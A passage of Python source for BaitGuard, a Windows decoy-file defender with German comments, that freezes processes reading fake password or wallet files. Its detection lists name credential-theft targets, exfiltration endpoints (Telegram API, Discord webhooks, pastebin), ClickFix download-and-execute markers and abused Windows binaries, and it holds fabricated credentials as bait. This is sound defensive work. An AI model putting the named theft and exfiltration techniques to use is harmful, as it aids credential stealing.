"""BaitGuard - legt Koeder-Dateien (gefaelschte Passwoerter/Wallets) aus und friert
jedes Programm ein, das eine davon anfasst. Normale Programme oeffnen diese Dateien nie.

Funktionsweise: Windows-Ueberwachung (Audit, Ereignis 4663) meldet jeden Zugriff auf die
Koeder. BaitGuard abonniert diese Ereignisse live und haelt den Prozess an.

Abgedeckte Angriffswege:
  - Lesen / Kopieren / Hochladen           -> Lesezugriff wird gemeldet
  - Verschieben, Umbenennen, Loeschen      -> Loesch-Zugriff wird gemeldet, Koeder wird neu ausgelegt
  - Ordner des Koeders verschieben         -> Loesch-Zugriff auf den Ordner wird gemeldet
  - Lesen nach dem Verschieben, Hardlink,  -> Datei wird an ihrer Datei-ID erkannt, nicht nur am Pfad
    Schattenkopie (VSS)
  - Rechte/Besitzer der Datei aendern      -> wird gemeldet
  - Ueberwachung abschalten, Protokoll     -> Ereignis 4719/1102 wird gemeldet, alle 15 s Selbstpruefung
    loeschen, Koeder-Ueberwachung entfernen   repariert und meldet
  - Zugriff waehrend BaitGuard nicht lief  -> wird beim Start aus dem Windows-Protokoll nachgemeldet
Grenzen: Ein Angreifer mit Admin-Rechten kann BaitGuard beenden oder die Platte roh lesen.
Windows liefert die Ereignisse mit ca. 1 s Verzoegerung.

Start:       python baitguard.py            (fragt nach Admin-Rechten)
Entfernen:   Button "Koeder entfernen" oder  python baitguard.py --uninstall
Selbsttest:  python baitguard.py --selftest (ohne Admin, prueft nur die Logik)
"""
import contextlib
import ctypes
import datetime
import hashlib
import json
import os
import queue
import re
import shutil
import subprocess
import sys
import threading
import time
import xml.etree.ElementTree as ET


def _harden_environment():
    """Systempfade von Windows selbst (Kernel/HKLM) statt aus Umgebungsvariablen. Benutzer-Variablen stehen in
    HKCU\\Environment, jedes Programm des Benutzers kann sie setzen - und die geplante Aufgabe startet BaitGuard
    MIT ADMIN-RECHTEN und genau diesen Variablen. Ein umgebogenes %ProgramFiles% liesse sonst eine fremde
    MpCmdRun.exe als Admin laufen, %ProgramData% die Einstellungen beim Angreifer liegen, PSModulePath fremde
    PowerShell-Module laden (bekannte UAC-Umgehung wie bei "SilentCleanup"/%windir%)."""
    import winreg
    k32 = ctypes.windll.kernel32
    buf = ctypes.create_unicode_buffer(260)
    k32.GetSystemWindowsDirectoryW(buf, 260)
    win = buf.value or "C:\\Windows"
    drive = win[:2]

    def hklm(sub, name, default):
        try:
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, sub, 0, winreg.KEY_READ | winreg.KEY_WOW64_64KEY) as k:
                v = str(winreg.QueryValueEx(k, name)[0])
        except OSError:
            return default
        v = re.sub("%systemdrive%", lambda _: drive, v, flags=re.I)
        return re.sub("%systemroot%", lambda _: win, v, flags=re.I)

    cv, pl = r"SOFTWARE\Microsoft\Windows\CurrentVersion", r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList"
    pf = hklm(cv, "ProgramFilesDir", drive + "\\Program Files")
    pf86 = hklm(cv, "ProgramFilesDir (x86)", drive + "\\Program Files (x86)")
    pd = hklm(pl, "ProgramData", drive + "\\ProgramData")
    s32 = os.path.join(win, "System32")
    psm = os.path.join(s32, "WindowsPowerShell", "v1.0", "Modules")
    for k, v in {"SystemRoot": win, "windir": win, "SystemDrive": drive, "ProgramFiles": pf, "ProgramW6432": pf,
                 "ProgramFiles(x86)": pf86, "CommonProgramFiles": hklm(cv, "CommonFilesDir", pf + "\\Common Files"),
                 "CommonProgramW6432": hklm(cv, "CommonFilesDir", pf + "\\Common Files"),
                 "CommonProgramFiles(x86)": hklm(cv, "CommonFilesDir (x86)", pf86 + "\\Common Files"),
                 "ProgramData": pd, "ALLUSERSPROFILE": pd, "ComSpec": os.path.join(s32, "cmd.exe"),
                 "PSModulePath": os.path.join(pf, "WindowsPowerShell", "Modules") + ";" + psm}.items():
        os.environ[k] = v
    # Windows-Ordner zuerst: netsh/schtasks & Co. koennen nicht aus einem Benutzerordner kommen
    first = [s32, win, os.path.join(s32, "Wbem"), os.path.join(s32, "WindowsPowerShell", "v1.0")]
    rest = [p for p in os.environ.get("PATH", "").split(";") if p and os.path.normcase(p) not in map(os.path.normcase, first)]
    os.environ["PATH"] = ";".join(first + rest)
    # Benutzerordner aus dem Anmelde-Token (HKLM ProfileList), nicht aus %USERPROFILE%
    k32.GetCurrentProcess.restype = ctypes.c_void_p
    tok, size, pb = ctypes.c_void_p(), ctypes.c_ulong(1024), ctypes.create_unicode_buffer(1024)
    if not ctypes.windll.advapi32.OpenProcessToken(ctypes.c_void_p(k32.GetCurrentProcess()), 0x0008, ctypes.byref(tok)):
        return
    try:
        if not ctypes.windll.userenv.GetUserProfileDirectoryW(tok, pb, ctypes.byref(size)) or not pb.value:
            return
    finally:
        k32.CloseHandle(tok)
    prof = pb.value
    inside = lambda p: os.path.normcase(os.path.abspath(p or "")).startswith(os.path.normcase(prof) + "\\")
    os.environ["USERPROFILE"] = prof
    for k, sub in (("APPDATA", "AppData\\Roaming"), ("LOCALAPPDATA", "AppData\\Local"),
                   ("TEMP", "AppData\\Local\\Temp"), ("TMP", "AppData\\Local\\Temp")):
        if not inside(os.environ.get(k)):  # sonst legt BaitGuard (Admin) Koeder/Profile z. B. in C:\Windows an
            os.environ[k] = os.path.join(prof, sub)


if os.name == "nt":
    _harden_environment()
SYSTEM32 = os.path.join(os.environ.get("SystemRoot", "C:\\Windows"), "System32")


def sysexe(name):
    """Windows-Programm immer mit vollem Pfad: nie eine gleichnamige Datei aus dem aktuellen Ordner."""
    return os.path.join(SYSTEM32, name)


POWERSHELL = os.path.join(SYSTEM32, "WindowsPowerShell", "v1.0", "powershell.exe")


def powershell(script, modules, **kw):
    """Admin-PowerShell nur mit Windows-eigenen Modulen, per festem Pfad geladen. Automatisches Laden ist aus:
    sonst gewaenne ein Modul aus Dokumente\\WindowsPowerShell\\Modules (beschreibbar fuer jedes Programm)."""
    mdir = os.path.join(SYSTEM32, "WindowsPowerShell", "v1.0", "Modules")
    pre = "$PSModuleAutoLoadingPreference='None';" + "".join(
        f"Import-Module '{os.path.join(mdir, m)}' -ErrorAction Stop;" for m in modules)
    return subprocess.run([POWERSHELL, "-NoProfile", "-NonInteractive", "-Command", pre + script], **kw)


# Programm und Daten liegen dort, wo nur Admins schreiben duerfen. Sonst koennte Malware ohne
# Admin-Rechte das Programm austauschen, das beim Start mit Admin-Rechten laeuft.
def install_dir(value=None):
    """Installationsordner: im Setup waehlbar, steht in HKLM (nur Admins schreiben dort); das Setup riegelt ihn
    ab. Nur ein Ordner namens BaitGuard auf einem Laufwerk zaehlt, nie eine Laufwerkswurzel oder ein Netzpfad:
    die Deinstallation loescht diesen Ordner."""
    default = os.path.join(os.environ.get("ProgramFiles", "C:\\Program Files"), "BaitGuard")
    if value is None:
        try:
            import winreg
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, "Software\\BaitGuard", 0,
                                winreg.KEY_READ | winreg.KEY_WOW64_64KEY) as k:
                value = winreg.QueryValueEx(k, "InstallDir")[0]
        except OSError:
            return default
    d = os.path.normpath(str(value))
    drive, rest = os.path.splitdrive(d)
    if len(drive) != 2 or not rest.startswith("\\") or os.path.basename(d).lower() != "baitguard":
        return default
    return d


PROGRAM_DIR = install_dir()
APP_DIR = os.path.join(os.environ.get("ProgramData", "C:\\ProgramData"), "BaitGuard")
OLD_APP_DIR = os.path.join(os.environ.get("LOCALAPPDATA", "."), "BaitGuard")
STATE = os.path.join(APP_DIR, "baits.json")
LAST_SEEN = os.path.join(APP_DIR, "last_seen.txt")
LOG = os.path.join(APP_DIR, "events.log")
CLEAN_EXIT = os.path.join(APP_DIR, "clean_exit")
UPDATER_MARK = os.path.join(APP_DIR, "updater_pid")
HEARTBEAT = os.path.join(APP_DIR, "heartbeat")  # laufende Instanz tickt hier; die Minuten-Aufgabe ersetzt eine angehaltene
HEARTBEAT_STALE = 90  # Sekunden ohne Tick -> Instanz gilt als haengend/angehalten


def beat():
    try:
        os.utime(HEARTBEAT, None) if os.path.exists(HEARTBEAT) else open(HEARTBEAT, "w").close()
    except OSError:
        pass


def heartbeat_fresh():
    """Tickt die laufende Instanz noch? Ein angehaltener (suspendierter) Prozess tickt nicht mehr."""
    try:
        return time.time() - os.path.getmtime(HEARTBEAT) < HEARTBEAT_STALE
    except OSError:
        return False


def heartbeat_loop():
    while not STOPPING.is_set():
        beat()
        STOPPING.wait(20)


def mark_updater():
    """Der Updater (Admin) traegt sich ein: PID, Pfad, Zeit. Mehrere Updates hintereinander bleiben alle gueltig (Nachmelden!)."""
    keep = []
    try:
        with open(UPDATER_MARK) as f:
            keep = [l for l in f.read().splitlines() if l.count("|") == 2 and time.time() - float(l.rsplit("|", 1)[1]) < 86400]
    except (OSError, ValueError):
        pass
    keep.append(f"{os.getpid()}|{os.path.normcase(sys.executable)}|{time.time():.0f}")
    with open(UPDATER_MARK, "w") as f:
        f.write(chr(10).join(keep[-20:]))


def is_updater(pid, path):
    """True, wenn ein Updater mit genau dieser PID UND diesem Pfad in den letzten 24 h eingetragen wurde (Ordner nur fuer Admins schreibbar)."""
    try:
        with open(UPDATER_MARK) as f:
            for l in f.read().splitlines():
                p, exe, t = l.split("|")
                if p == str(pid) and exe == os.path.normcase(path) and time.time() - float(t) < 86400:
                    return True
    except (OSError, ValueError):
        pass
    return False
RETIRED = os.path.join(APP_DIR, "retired.json")  # Koeder, deren Ordner ein echtes Programm uebernommen hat
GUARD_LOCK = threading.Lock()
SYSMON_CHANNEL = "Microsoft-Windows-Sysmon/Operational"
DEFENDER_CHANNEL = "Microsoft-Windows-Windows Defender/Operational"
DEFENDER_PROVIDER = "Microsoft-Windows-Windows Defender"
OWN_EXE = os.path.join(PROGRAM_DIR, "BaitGuard.exe").lower()
MPCMDRUN = os.path.join(os.environ.get("ProgramFiles", "C:\\Program Files"), "Windows Defender", "MpCmdRun.exe")
OWN_AUDIT_CHANGES = []  # UTC-Zeitpunkte, an denen BaitGuard selbst auditpol gesetzt hat (-> kein Alarm 4719)
# Prozessrechte, mit denen man BaitGuard beenden, anhalten oder Code einschleusen kann
PROC_TERMINATE, PROC_CREATE_THREAD, PROC_VM_WRITE, PROC_SUSPEND_RESUME = 0x1, 0x2, 0x20, 0x800
DANGEROUS_PROC_ACCESS = PROC_TERMINATE | PROC_CREATE_THREAD | PROC_VM_WRITE | PROC_SUSPEND_RESUME
FROZEN = {}  # pid -> Startzeit; von uns eingefrorene Prozesse
FROZEN_THREADS = {}  # pid -> Thread-IDs beim Einfrieren
DROPPERS = {}  # pid -> [pid, ...] mit eingefrorene Starter-Programme (gehen mit "Fortsetzen"/"Beenden" mit)
STOPPING = threading.Event()
# Audit-Unterkategorie "Dateisystem" per GUID, weil der Name auf deutschem Windows anders heisst.
FILE_SYSTEM_AUDIT = "{0CCE921D-69AE-11D9-BED3-505054503030}"
NS = {"e": "http://schemas.microsoft.com/win/2004/08/events/event"}

READ_DATA, WRITE_DATA, APPEND_DATA = 0x1, 0x2, 0x4
DELETE, WRITE_DAC, WRITE_OWNER = 0x10000, 0x40000, 0x80000
FILE_AUDIT = READ_DATA | WRITE_DATA | APPEND_DATA | DELETE | WRITE_DAC | WRITE_OWNER
DELETE_CHILD = 0x40
DIR_AUDIT = DELETE | DELETE_CHILD | WRITE_DAC | WRITE_OWNER  # kein Auflisten: macht Explorer staendig
CHECK_SECONDS = 15

# Windows-eigene Leser (Defender-Scan, Suchindex). Nur vertraut, wenn sie auch im Systemordner liegen,
# sonst koennte sich Malware einfach "msmpeng.exe" nennen.
SYSTEM_DIRS = {"c:\\windows", "c:\\windows\\system32", "c:\\windows\\syswow64",  # nur Admins schreiben
               "c:\\windows\\system32\\wbem"}  # WmiPrvSE liest Festplatten-Infos fuer Hardware-Tools
DEFENDER_DIRS = ("c:\\programdata\\microsoft\\windows defender\\platform\\",
                 "c:\\program files\\windows defender\\")
# Installierte Programme und Windows-Apps (SearchHost, Widgets): nur Admins/TrustedInstaller schreiben dort
ADMIN_PREFIXES = ("c:\\program files\\", "c:\\program files (x86)\\", "c:\\windows\\systemapps\\")
WIN_PREFIX = "c:\\windows\\"  # nur TrustedInstaller schreibt in SystemApps: dort reicht der Ort
# Signierte Programme, die ihren eigenen Passwort-/Cookie-Speicher lesen; jedes andere signierte = Warnung
STORE_OWNERS = {"Chrome": {"chrome.exe"}, "Edge": {"msedge.exe"}, "Brave": {"brave.exe"},
                "Discord": {"discord.exe"}, "Telegram": {"telegram.exe"}, "Steam": {"steam.exe"},
                "Roblox": {"robloxplayerbeta.exe", "robloxstudiobeta.exe", "robloxplayerlauncher.exe",
                           "robloxcrashhandler.exe"},
                "Minecraft": {"minecraft.exe", "minecraftlauncher.exe"}}
TRUSTED_NAMES = {"msmpeng.exe", "mpdefendercoreservice.exe", "nissrv.exe", "mssense.exe",
                 "searchindexer.exe", "searchprotocolhost.exe", "searchfilterhost.exe"}
# Einfrieren dieser Prozesse wuerde Windows lahmlegen: nur warnen.
NEVER_FREEZE = {"explorer.exe", "csrss.exe", "lsass.exe", "services.exe", "smss.exe",
                "wininit.exe", "winlogon.exe", "svchost.exe", "dwm.exe"}
# Signiert, aber fuehren beliebigen Fremdcode aus (Skripte): Signatur sagt nichts -> trotzdem einfrieren.
SCRIPT_HOSTS = {"powershell.exe", "pwsh.exe", "powershell_ise.exe", "cmd.exe", "wscript.exe", "cscript.exe",
                "mshta.exe", "rundll32.exe", "regsvr32.exe", "msbuild.exe", "installutil.exe", "regasm.exe",
                "regsvcs.exe", "wmic.exe", "certutil.exe", "bitsadmin.exe", "curl.exe", "conhost.exe",
                "python.exe", "pythonw.exe", "py.exe", "pyw.exe", "node.exe", "java.exe", "javaw.exe",
                "autohotkey.exe", "autohotkey64.exe", "autoit3.exe", "autoit3_x64.exe", "msiexec.exe",
                # signierte Windows-Werkzeuge, die Angreifer missbrauchen (LOLBAS): packen, einschleusen, ausfuehren
                "tar.exe", "mavinject.exe", "ttdinject.exe", "tttracer.exe", "scriptrunner.exe",
                "syncappvpublishingserver.exe", "sudo.exe", "wuauclt.exe", "sdbinst.exe", "edit.exe"}
PS_CHANNEL = "Microsoft-Windows-PowerShell/Operational"
PROGRAM_DIRS = [os.environ.get("ProgramFiles", "C:\\Program Files"),
                os.environ.get("ProgramFiles(x86)", "C:\\Program Files (x86)")]
STORES = os.path.join(APP_DIR, "stores.json")  # echte Passwort-Speicher, auf die BaitGuard eine SACL gesetzt hat
STORE_ERRORS = set()
FULL_SCAN = {"checked": 0.0, "last": None, "running": False}
SETTINGS_FILE = os.path.join(APP_DIR, "settings.json")  # liegt im gesperrten Datenordner: nur Admins aendern
DEFAULT_SETTINGS = {"reaction": "freeze", "block_internet": True, "guard_stores": True, "guard_clipboard": True,
                    "guard_autostart": True, "guard_dns": True, "guard_powershell": True, "full_scan": True,
                    "full_scan_days": 30, "log_info": True, "weekly_report": False, "quarantine": True,
                    "guard_ransom": True, "language": "auto"}
REACTIONS = ("freeze", "kill", "warn")
LANGS = ("auto", "de", "en", "es", "fr", "it", "nl", "pt", "pl", "tr", "ru")  # auto = Sprache von Windows
SCAN_DAYS = (7, 14, 30)
SETTINGS = dict(DEFAULT_SETTINGS)
VERSION = "1.0.4"  # muss zum Git-Tag passen (v1.0.0)
GITHUB_REPO = "socialtommy/BaitGuard"  # "Besitzer/BaitGuard" - nach dem Hochladen eintragen, sonst Update ueber das lokale Skript
QUARANTINE_DIR = os.path.join(APP_DIR, "quarantine")  # gesperrter Datenordner: nur Admins
QUARANTINE = os.path.join(APP_DIR, "quarantine.json")
# Ransomware-Verhalten (Sysmon 11/26): so viele Treffer in so vielen Sekunden -> einfrieren
RANSOM_LIMIT, RANSOM_WINDOW = 15, 20
USER_DIRS = ("\\documents\\", "\\pictures\\", "\\desktop\\", "\\videos\\", "\\music\\",
             "\\dokumente\\", "\\bilder\\")  # OneDrive benennt seine Ordner deutsch
DOC_EXT = (".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf", ".txt", ".csv", ".rtf", ".odt", ".ods",
           ".jpg", ".jpeg", ".png", ".heic", ".psd", ".mp4", ".mov", ".zip", ".7z", ".rar")
DOWNLOAD_EXT = (".crdownload", ".part", ".partial", ".download", ".tmp")
ALLOWED = os.path.join(APP_DIR, "allowed.json")  # "Immer erlauben": [{"path", "sha256"}], nur Admins aendern
_HASHES = {}  # (Pfad, Groesse, Aenderungszeit) -> SHA-256
# harmlose Warnungen: Windows-Benachrichtigung statt Fenster, Schild bleibt gruen
TOAST_ACTIONS = ("nur gewarnt (verifizierte App)", "nur gewarnt (Systemprozess)")
WEEKLY = os.path.join(APP_DIR, "weekly.txt")  # Zeitpunkt des letzten Wochenberichts
UI_FILE = os.path.join(getattr(sys, "_MEIPASS", os.path.dirname(os.path.abspath(__file__))), "ui", "dashboard.html")
# "Ausfuehren"-Dialog/Explorer startet Skript-Programm mit Download/verstecktem Code = typischer ClickFix-Befehl
CLICKFIX_HOSTS = {"powershell.exe", "pwsh.exe", "mshta.exe", "cmd.exe", "wscript.exe", "cscript.exe", "rundll32.exe",
                  "msiexec.exe", "curl.exe", "certutil.exe", "bitsadmin.exe", "regsvr32.exe", "conhost.exe"}
CLICKFIX_RE = re.compile(r"\bhttps?:|\s-enc|frombase64string|\biex\b|invoke-expression|downloadstring"
                         r"|\s-w(?:indowstyle)?\s+hidden", re.I)
PS_CRED = ("login data", "local state", "network\\cookies", "leveldb", "telegram desktop", "cryptunprotectdata",
           "protecteddata]::unprotect", "encrypted_key", "wallet.dat", "roblosecurity")
PS_EXFIL = ("api.telegram.org", "discord.com/api/webhooks", "discordapp.com/api/webhooks", "uploadfile", "uploaddata",
            "uploadstring", "invoke-restmethod", "invoke-webrequest", "net.webclient", "pastebin.com", "transfer.sh",
            "gofile.io", "catbox.moe", "webhook.site")
# Spiele/Tools fragen oft die eigene IP ab: zu schwaches Signal zum Einfrieren, nur Protokoll
IP_LOOKUP = ("ip-api.com", "ipinfo.io", "api.ipify.org", "icanhazip.com", "ipwho.is")

FAKE_PASSWORDS = """Meine Passwoerter (NICHT LOESCHEN)
=================================
Google:   max.mustermann.privat@gmail.com / Sonne2019!kaffee
Amazon:   max.mustermann.privat@gmail.com / Amz#88412kd
Sparkasse Online-Banking: Anmeldename 4471920833 / PIN 58213
PayPal:   max.mustermann.privat@gmail.com / Pp_Sommer!2024
Binance:  maxm_trades / Bn9!xQ2lw#7
Seed (Ledger Backup): ladder piano orbit fringe usual tackle mercy shadow cliff ozone garlic remind
"""

CUSTOM = os.path.join(APP_DIR, "custom_baits.json")  # selbst angelegte Koeder: [{"path", "kind"}], nur Admins aendern
MAX_CUSTOM = 30
# Keine Bilder/PDFs/Office: Explorer liest fuer Vorschaubilder deren Inhalt und wuerde Alarm ausloesen.
BAIT_EXT = (".txt", ".csv", ".kdbx", ".dat", ".json", ".key", ".wallet", ".seco", ".ini", ".xml", ".log", ".bak")
_RESERVED = {"CON", "PRN", "AUX", "NUL"} | {f"{p}{i}" for p in ("COM", "LPT") for i in range(1, 10)}


def _hex4():
    return os.urandom(2).hex()


BAIT_KINDS = {  # Art -> (Standard-Dateiname, Inhalt)
    "passwords": ("Passwoerter.txt", lambda: FAKE_PASSWORDS.encode("utf-8")),
    "codes": ("2FA-Backup-Codes.txt", lambda: ("Google 2FA Backup-Codes\n" + "\n".join(
        f"{_hex4()} {_hex4()}" for _ in range(10))).encode()),
    "seed": ("wallet-seed.txt", lambda: b"MetaMask Seed - NICHT TEILEN\nmarble tiger elbow crush absent vintage hover "
                                        b"rail exotic gossip lumber spoon"),
    "bank": ("!Kontoauszuege_2025.csv", lambda: ("Datum;Buchungstext;Betrag;Saldo\n" + "\n".join(
        f"{d:02d}.03.2025;Lastschrift {os.urandom(3).hex().upper()};-{int.from_bytes(os.urandom(2), 'big') % 900 + 10},"
        f"{int.from_bytes(os.urandom(1), 'big') % 100:02d};" for d in range(1, 29))).encode("utf-8")),
    "keepass": ("!Passwoerter.kdbx", lambda: b"\x03\xd9\xa2\x9a\x67\xfb\x4b\xb5\x01\x00\x04\x00" + os.urandom(4084)),
    "wallet": ("wallet.dat", lambda: b"\x00\x00\x00\x00\x01\x00\x00\x00" + os.urandom(4088)),
}


def bait_kind(path):
    """Art eines Koeders ohne Programmordner (Desktop/Dokumente/eigene), sonst None."""
    for c in load_json(CUSTOM, []):
        if isinstance(c, dict) and c.get("path") == path and c.get("kind") in BAIT_KINDS:
            return c["kind"]
    name = os.path.basename(path)
    return next((k for k, (n, _) in BAIT_KINDS.items() if n == name), None)


def in_profile(path, profile=None):
    profile = profile or os.environ.get("USERPROFILE", "")
    if not profile:
        return False
    profile = os.path.normcase(os.path.abspath(profile))
    return os.path.normcase(os.path.abspath(path)).startswith(profile + "\\")


def custom_bait_problem(folder, name, kind, count, profile=None):
    """Fehlercode fuer einen neuen eigenen Koeder, "" = ok. Name kommt aus dem Fenster: unsicher."""
    if kind not in BAIT_KINDS or count >= MAX_CUSTOM:
        return "limit" if kind in BAIT_KINDS else "name"
    if (not isinstance(name, str) or not re.fullmatch(r'[^\\/:*?"<>|\x00-\x1f]{1,80}', name)
            or name.endswith((".", " ")) or name.split(".")[0].upper().strip() in _RESERVED
            or not name.lower().endswith(BAIT_EXT)):
        return "name"
    folder = os.path.abspath(folder or "")
    if len(os.path.join(folder, name)) >= 250:  # ohne "LongPathsEnabled" scheitert Windows ab 260 Zeichen
        return "folder"
    # Nur im eigenen Benutzerordner; OneDrive wuerde den Koeder synchronisieren (= lesen) -> Fehlalarm
    if not os.path.isdir(folder) or not in_profile(os.path.join(folder, name), profile) or "onedrive" in folder.lower():
        return "folder"
    d = folder
    while in_profile(d, profile):  # Junction im Pfad koennte BaitGuard (Admin) nach C:\Windows umlenken
        if is_reparse(d):
            return "link"
        d = os.path.dirname(d)
    if os.path.lexists(os.path.join(folder, name)):
        return "exists"  # nie eine echte Datei ueberschreiben
    return ""


def custom_baits():
    """Eigene Koeder aus der Datei - jeder Pfad wird erneut geprueft (die Datei koennte manipuliert sein):
    nur im Benutzerordner, sichere Endung, keine Shell-Sonderzeichen."""
    return [c for c in load_json(CUSTOM, []) if isinstance(c, dict) and c.get("kind") in BAIT_KINDS
            and isinstance(c.get("path"), str) and in_profile(c["path"])
            and c["path"].lower().endswith(BAIT_EXT) and not re.search(r'[&|<>^"%\r\n]', c["path"])]


def add_custom_bait(folder, name, kind, replaces=None):
    """replaces: eigener Koeder, der gerade verschoben wird (zaehlt nicht doppelt gegen das Limit)."""
    custom = custom_baits()
    count = len(custom) - any(c["path"] == replaces for c in custom)
    err = custom_bait_problem(folder, name, kind, count)
    if not err:
        path = os.path.join(os.path.abspath(folder), name)
        save_json(CUSTOM, custom + [{"path": path, "kind": kind}])
        retired = load_json(RETIRED, [])
        if path in retired:
            save_json(RETIRED, [r for r in retired if r != path])
        log(f"Eigener Koeder angelegt: {path}")
    return err


def delete_bait(path):
    """Koeder entfernen. Standard-Koeder kommen auf die Liste "nicht neu auslegen"."""
    state = load_state()
    entry = next((x for x in state if x.get("path") == path), None)
    if not entry:
        return "gone"
    if any(is_reparse(x) for x in bait_chain(path, entry.get("root"))):
        return "link"
    custom = custom_baits()
    rest = [c for c in custom if c["path"] != path]
    if len(rest) != len(custom):
        save_json(CUSTOM, rest)
    else:
        save_json(RETIRED, sorted(set(load_json(RETIRED, [])) | {path}))
    remove_bait(path, entry.get("root"))
    save_state([x for x in state if x.get("path") != path])
    log(f"Koeder vom Benutzer entfernt: {path}")
    return ""


def move_bait(path, folder):
    entry = next((x for x in load_state() if x.get("path") == path), None)
    kind = bait_kind(path) if entry and not entry.get("root") else None
    if not kind:
        return "fixed" if entry else "gone"  # Koeder in Programmordnern (Wallets, Browser) bleiben, wo Diebe suchen
    name = os.path.basename(path)
    custom = custom_baits()
    err = custom_bait_problem(folder, name, kind, len(custom) - any(c["path"] == path for c in custom))
    return err or delete_bait(path) or add_custom_bait(folder, name, kind)


def log(line):
    if not SETTINGS["log_info"] and line.startswith(("Info:", "INFO:")):
        return
    os.makedirs(APP_DIR, exist_ok=True)
    with open(LOG, "a", encoding="utf-8") as f:
        f.write(f"{datetime.datetime.now():%Y-%m-%d %H:%M:%S}  {line}\n")


# ---------------------------------------------------------------- reine Logik (testbar)

def parse_event(xml_text):
    """Security-/Sysmon-Ereignis-XML -> dict(id, provider, object, pid, process, mask, failed, time, data)."""
    root = ET.fromstring(xml_text)
    data = {d.get("Name"): (d.text or "") for d in root.iterfind(".//e:EventData/e:Data", NS)}
    eid = root.find(".//e:System/e:EventID", NS)
    prov = root.find(".//e:System/e:Provider", NS)
    kw = root.find(".//e:System/e:Keywords", NS)
    # Keyword-Bit "Audit Failure": Zugriff wurde verweigert (Koeder ist gesperrt)
    failed = kw is not None and bool(int(kw.text or "0", 16) & 0x10000000000000)
    pid_text = data.get("ProcessId") or data.get("SourceProcessId") or ""
    t = root.find(".//e:System/e:TimeCreated", NS)
    when = None
    if t is not None and t.get("SystemTime"):
        stamp = t.get("SystemTime").rstrip("Z")
        if "." in stamp:  # Windows liefert 7 Nachkommastellen, Python 3.10 kann max. 6
            head, frac = stamp.split(".")
            stamp = f"{head}.{frac[:6]}"
        when = datetime.datetime.fromisoformat(stamp).replace(tzinfo=datetime.timezone.utc)
    return {"id": int(eid.text) if eid is not None else 0,
            "provider": prov.get("Name", "") if prov is not None else "",
            "object": data.get("ObjectName", ""), "pid": int(pid_text, 0) if pid_text else 0,
            "process": data.get("ProcessName") or data.get("Image") or data.get("SourceImage") or "",
            "mask": int(data.get("AccessMask") or "0", 0), "failed": failed, "time": when, "data": data}


def describe_mask(mask):
    if mask & DELETE:
        return "verschoben/umbenannt/geloescht"
    if mask & (WRITE_DAC | WRITE_OWNER):
        return "Rechte/Besitzer geaendert"
    if mask & (WRITE_DATA | APPEND_DATA) and not mask & READ_DATA:
        return "veraendert/ueberschrieben"
    return "gelesen"


ACCESS_TEXT = {  # verstaendlicher Satz je Zugriffsart: (blockiert, durchgekommen)
    "gelesen": ("wollte die Datei lesen – Windows hat es blockiert, nichts gestohlen", "hat die Datei gelesen"),
    "veraendert/ueberschrieben": ("wollte die Datei ändern – Windows hat es blockiert, die Datei ist unverändert",
                                  "hat die Datei geändert"),
    "verschoben/umbenannt/geloescht": ("wollte die Datei umbenennen, verschieben oder löschen – Windows hat es "
                                       "blockiert, die Datei ist unverändert", "hat die Datei umbenannt, verschoben oder gelöscht"),
    "Rechte/Besitzer geaendert": ("wollte die Zugriffsrechte der Datei ändern – Windows hat es blockiert",
                                  "hat die Zugriffsrechte der Datei geändert"),
}


def access_text(mask, failed):
    return ACCESS_TEXT[describe_mask(mask)][0 if failed else 1]


def in_system_dir(path):
    """Liegt das Programm direkt in einem Ordner, in den nur Admins schreiben duerfen?
    (Unterordner wie C:\\Windows\\Temp oder System32\\Tasks sind fuer jeden beschreibbar.)"""
    p = (path or "").lower()
    return os.path.dirname(p) in SYSTEM_DIRS or p.startswith(DEFENDER_DIRS)


class _GUID(ctypes.Structure):
    _fields_ = [("d1", ctypes.c_uint32), ("d2", ctypes.c_uint16), ("d3", ctypes.c_uint16),
                ("d4", ctypes.c_ubyte * 8)]


class _WTFileInfo(ctypes.Structure):
    _fields_ = [("cbStruct", ctypes.c_uint32), ("path", ctypes.c_wchar_p), ("hFile", ctypes.c_void_p),
                ("known", ctypes.c_void_p)]


class _WTData(ctypes.Structure):
    _fields_ = [("cbStruct", ctypes.c_uint32), ("policy", ctypes.c_void_p), ("sip", ctypes.c_void_p),
                ("ui", ctypes.c_uint32), ("revocation", ctypes.c_uint32), ("union", ctypes.c_uint32),
                ("file", ctypes.POINTER(_WTFileInfo)), ("state_action", ctypes.c_uint32),
                ("state", ctypes.c_void_p), ("url", ctypes.c_wchar_p), ("prov_flags", ctypes.c_uint32),
                ("ui_context", ctypes.c_uint32), ("sig_settings", ctypes.c_void_p)]


_SIGNED = {}


def is_signed(path):
    """Gueltige eingebettete Authenticode-Signatur (WinVerifyTrust, offline, Millisekunden)?
    shortcut: Katalog-signierte Windows-Dateien gelten als unsigniert; die fassen keine Koeder an."""
    if not path or not os.path.isfile(path):
        return False
    key = (path.lower(), os.path.getmtime(path), os.path.getsize(path))  # Austausch (auch bei gefaelschtem Zeitstempel) -> neu pruefen
    if key not in _SIGNED:
        action = _GUID(0x00AAC56B, 0xCD44, 0x11D0, (ctypes.c_ubyte * 8)(0x8C, 0xC2, 0x00, 0xC0, 0x4F, 0xC2, 0x95, 0xEE))
        fi = _WTFileInfo(ctypes.sizeof(_WTFileInfo), path, None, None)
        data = _WTData(cbStruct=ctypes.sizeof(_WTData), ui=2, union=1, file=ctypes.pointer(fi), state_action=1,
                       prov_flags=0x1000)  # 2 = keine UI, 1 = Datei, 1 = pruefen, 0x1000 = nicht ins Internet
        wvt = ctypes.windll.wintrust.WinVerifyTrust
        wvt.argtypes = [ctypes.c_void_p, ctypes.POINTER(_GUID), ctypes.POINTER(_WTData)]
        wvt.restype = ctypes.c_long
        ok = wvt(None, ctypes.byref(action), ctypes.byref(data)) == 0
        data.state_action = 2  # Pruefdaten freigeben
        wvt(None, ctypes.byref(action), ctypes.byref(data))
        _SIGNED[key] = ok
    return _SIGNED[key]


def classify(process_path, pid, own_pid):
    """'ignore' | 'alert' | 'signed' | 'freeze'"""
    p = (process_path or "").lower()
    name = os.path.basename(p)
    if pid == 0 or pid == own_pid or p == OWN_EXE:  # auch fruehere BaitGuard-Instanzen
        return "ignore"
    if pid == 4:  # Kernel, z. B. Zugriff ueber eine Netzwerkfreigabe: nicht einfrierbar
        return "alert"
    if name in TRUSTED_NAMES and in_system_dir(p):
        return "ignore"
